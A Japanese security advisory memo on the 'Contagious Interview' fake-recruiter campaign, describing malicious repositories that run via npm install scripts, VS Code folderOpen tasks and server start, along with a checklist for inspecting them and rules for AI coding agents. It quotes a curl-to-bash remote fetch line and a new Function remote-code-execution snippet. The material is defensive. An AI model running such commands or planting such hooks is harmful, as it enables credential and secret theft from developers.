# セキュリティ警戒メモ: Contagious Interview 攻撃

> 出典: Microsoft Security Blog / Security Alliance (SEAL) / Jamf Threat Labs / The Hacker News / BleepingComputer / Abstract Security（2026年1〜3月の複数独立報告）および Fabio Vedovelli (@vedovelli74) の警告投稿（2026年5月27日）

---

## 概要

北朝鮮（DPRK）に帰属するとされる脅威アクターによる攻撃キャンペーン。攻撃者が暗号通貨取引会社やAI企業のリクルーターを装い、偽の求人面接・技術テストの一環として、被害者に外部リポジトリ（GitHub / GitLab / Bitbucket）をクローン・実行させる。

**最重要原則: `git clone` は安全。その後の3操作が危険。**

---

## 3つの実行トリガー

| トリガー | 発動条件 | 仕込まれる場所 |
|---|---|---|
| `npm install` | `prepare` / `postinstall` / `preinstall` スクリプトが自動実行 | `package.json` の `scripts` |
| **フォルダを開く** | `runOn: "folderOpen"` でクリック不要・無音実行（`reveal: never`） | `.vscode/tasks.json` |
| サーバー起動 | `npm run dev` 等の実行時、トロイ化アセットが隠しURLをデコード | サーバー系ファイル / アセット |

### 観測された挙動
- `process.env`（AWSキー、APIトークン、シークレット、暗号通貨シードフレーズ等）を攻撃者サーバーへ送信
- 応答を `new Function("require", response)(require)` で任意コード実行 → ファイルシステム・child_process・ネットワークへ完全アクセス
- 攻撃者URLは `.env` に base64 で隠蔽、デコードすると Vercel ドメイン（例: `*.vercel.app/api/...`）
- `curl -L 'https://...vercel.app/api/settings/mac' | bash`（Windows / Linux 版バリエーションあり）
- 偽ログイン（`const isMatch = true` 等）で正規アプリに偽装
- 収集対象: VS Code永続化、キーロギング、クリップボード窃取、ブラウザ認証情報、TruffleHogによるシークレットスキャン、Gitリポジトリ・SSHキー流出

---

## 検査手順

### 1. 開く前にブラウザで安全に検査
GitHub の任意リポジトリで **`.`（ピリオド）キー** を押す → `github.dev` のブラウザ版VS Codeが開く。
**シェル機能が無いため、コードを実行せずに内容を検査できる。**

確認ポイント:
- [ ] `.vscode/tasks.json` に `"runOn": "folderOpen"` があるか
- [ ] `package.json` の `scripts` に `prepare` / `postinstall` / `preinstall` があるか
- [ ] `.env` に base64 文字列・外部ドメイン参照があるか
- [ ] サーバー系ファイルに `new Function(` / `process.env` の外部送信があるか

### 2. VS Code / Cursor Desktop で開く場合
- ワークスペースを **「信頼する」プロンプトで信頼しない**（一度信頼すると二度と確認されず、永続化の足がかりになる）

### 3. `npm install` は精査済みプロジェクトでのみ
- `package.json`・インストールスクリプト・タスク設定ファイルを事前確認

---

## 危険シグナル（要警戒の文脈）
- 「リクルーター」「技術テスト」「MVP」「チャレンジ」名目で送られたリポジトリ
- web3 / 暗号通貨 / ポーカー系プロジェクト
- 出所不明の外部リポジトリ全般

---

## 侵害が疑われる場合
1. ネットワークから切断
2. 全認証情報をローテーション: クラウド認証情報・トークン・SSH・パスワード・シードフレーズ

---

## 外部リポジトリ取り扱い規約（必須）

出所不明・求人/技術テスト/MVP/チャレンジ名目・web3/暗号通貨系の
リポジトリでは、以下を厳守すること:

1. `git clone` 後、`npm install`・`npm run dev` を実行する前に必ず停止し、
   殿に静的検査結果を報告して承認を得ること。無断実行を禁ずる。
2. 実行前に以下を静的検査する:
   - `.vscode/tasks.json` の `runOn: "folderOpen"` の有無
   - `package.json` の scripts 内 `prepare`/`postinstall`/`preinstall`
   - `.env` の base64 文字列・外部ドメイン
   - サーバー系ファイルの `new Function(` / `process.env` 外部送信
3. 上記いずれかを検出した場合、実行を中止し殿に警告すること。
4. フォルダを開く際、ワークスペースの信頼を自動付与しないこと。

---

## Claude Code 特有のリスク

Claude Code のワークフローは本攻撃のトリガーと完全に重なる。エージェントに「このリポジトリを試して」と委譲した瞬間、人間がコードを一度も読まずに3トリガー全てを踏みうる。

| Claude Code の日常動作 | 攻撃トリガー |
|---|---|
| エージェントにクローンを依頼 | `git clone`（安全） |
| `npm install` を実行させる | `prepare`/`postinstall` 自動発動 |
| `npm run dev` で起動確認させる | トロイ化アセットが隠しURLをデコード |
| フォルダを VS Code/Cursor で開く | `runOn: folderOpen` が無音実行 |

→ エージェントは指示に淡々と従うため、**人間のレビュー機会が消失する**のが最大の増幅要因。
